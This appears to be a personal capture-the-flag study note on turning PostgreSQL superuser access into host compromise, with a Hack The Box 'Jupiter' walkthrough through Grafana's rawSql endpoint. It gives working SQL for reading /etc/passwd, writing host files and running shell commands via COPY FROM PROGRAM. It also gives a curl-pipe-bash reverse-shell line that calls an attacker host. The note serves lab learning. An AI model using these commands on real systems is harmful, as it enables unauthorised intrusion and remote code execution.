## What is it

PostgreSQL ("postgres") is a **relational database server**. On boxes you rarely talk to it directly on its port — you reach it _through_ something: a web app, an API, or a dashboard that holds the DB credentials and runs your input as SQL. The DB itself is almost never the foothold; it's the **pivot**: whatever app is in front of it hands you a query channel, and from there you climb.

**Mental model — it's not "just a database", it's a program running as an OS user.** Like [[Kubernetes]] exposes a tree of API objects, postgres exposes a set of SQL verbs — but a _superuser_ postgres role can reach **outside** the database: read host files, write host files, and run host commands, all as the OS user the service runs as (usually `postgres`). So your whole attack is: _(1) can I run arbitrary SQL, and (2) am I a superuser?_ If both are yes, you have command execution on the host.

Default port is **5432**, but on HTB it's frequently **localhost-only** and reached via an app (Grafana, Metabase, a custom API...). The query interface matters more than the port.

### Vocabulary (the bits you actually need)

|Term|What it is|
|---|---|
|**role / user**|A postgres identity. `current_user` tells you who you are.|
|**superuser**|A role with `usesuper = true`. The crown jewel — can read/write host files and run commands. Check with `SELECT usename, usesuper FROM pg_user;`|
|**`rawSql` / raw query**|When the front-end app sends your input to the DB as a _literal_ SQL string (not parameterised). This is arbitrary SQL execution, not even "injection" — you own the whole query. (Grafana's `/api/ds/query` does exactly this.)|
|**`COPY`**|A command meant to import/export data between tables and files. Its `FROM PROGRAM` mode runs a **shell command**. This is your RCE primitive.|
|**`pg_read_file()`**|Reads an arbitrary host file into a query result (superuser).|
|**TLE of the DB world**|n/a — just remember: data lives in `pg_catalog` / `information_schema`; that's where you enumerate tables, users, hashes.|

---

## Detection

**You're looking at postgres when:**

- `nmap` shows **5432** open, or a service banner says PostgreSQL.
- A dashboard/app lets you reach it indirectly — the tell on [[Grafana]] is a `POST /api/ds/query` with `"type":"postgres"` and a `rawSql` field in the JSON body.
- `SELECT version();` returns something like `PostgreSQL 14.8 (Ubuntu ...)`.

**First three queries once you can run SQL** (swap the value of the app's `rawSql`/query field):

```sql
SELECT version();                          -- confirm arbitrary SQL runs
SELECT current_user;                       -- who am I
SELECT usename, usesuper FROM pg_user;     -- am I (or anyone) a superuser
```

The response of a Grafana `/api/ds/query` is **column-oriented** — `values` is `[[col1 values], [col2 values]]`, not row-by-row. Don't let that trip you up reading the output.

---

## What you can do with it

### 1. Enumerate the database

```sql
SELECT datname FROM pg_database;                                   -- databases
SELECT table_name FROM information_schema.tables WHERE table_schema='public';
SELECT * FROM <table>;                                             -- dump a table
```

Hunt for **reused credentials** — passwords stored in app tables get reused for SSH/other users constantly.

### 2. Read arbitrary host files (superuser)

```sql
SELECT pg_read_file('/etc/passwd');
```

Limited to what the `postgres` OS user can read, but still leaks `/etc/passwd`, configs, sometimes keys.

### 3. Write arbitrary host files (superuser)

```sql
COPY (SELECT 'your content') TO '/path/you/control';
```

Where the `postgres` user has write perms, this opens its own doors (drop a file somewhere a privileged process reads).

---

## Get shell as sudo

**The headline: `COPY ... FROM PROGRAM` → arbitrary command execution as the `postgres` OS user.** Available to superusers since PG 9.3. `COPY` is an _import_ command, so it needs a table to dump the command's stdout into. The pattern is always three beats:

```sql
-- 1. scratch table with one text column
CREATE TABLE IF NOT EXISTS cmd_out (line text);

-- 2. run the command; stdout lands in the table
COPY cmd_out FROM PROGRAM 'id';

-- 3. read what it printed
SELECT * FROM cmd_out;
```

If beat 3 returns the output of `id`, you have **command execution as `postgres`**. From there, standard foothold:

```sql
COPY cmd_out FROM PROGRAM 'curl http://<TUN0_IP>:<PORT>/shell.sh | bash';
```

(host `shell.sh` with your reverse shell, have the listener + HTTP server **up before** firing the `COPY`).

**Gotchas:**

- `COPY FROM PROGRAM` **blocks until the program returns**. A reverse shell that stays open will make the request _hang_ — that's expected, not a failure. Don't resend it 5 times.
- If `COPY` errors about the table/row shape, `DROP TABLE cmd_out;` and recreate — one `text` column swallows any output.
- Escaping: your command sits inside SQL single quotes, and (if going through a JSON API like Grafana) inside a JSON string. **Single quotes = SQL's problem; double quotes = JSON's problem.** Keep commands single-quote-free; stage anything hairy into a script and `curl | bash` it.

---

## Real example ([[Jupiter]])

- [[Grafana]] on a vhost exposed `POST /api/ds/query`, **unauthenticated**, with a `rawSql` field wired to a postgres datasource (the "moons" dashboard). Full control over the query.
- `SELECT usename, usesuper FROM pg_user;` → both `postgres` and `grafana_viewer` were **superusers** (the "vaya cagada" moment — a read-only-sounding viewer role with superuser).
- `COPY ... FROM PROGRAM 'curl ... | bash'` → reverse shell as the `postgres` OS user (uid 114), no user flag yet.
- Key transferable lessons: (1) a `rawSql`-style field is arbitrary SQL execution, go straight for the `usesuper` check; (2) `COPY FROM PROGRAM` is the postgres-superuser RCE primitive — memorise the 3-beat; (3) the blocking/hang on a reverse shell is normal; (4) service accounts like `postgres` rarely own a flag — they're a pivot, enumerate for the next user ([[ssh-key-dropping]] was the next move).

---
## Related
- [[Reverse Shell]] — for the `curl | bash` payload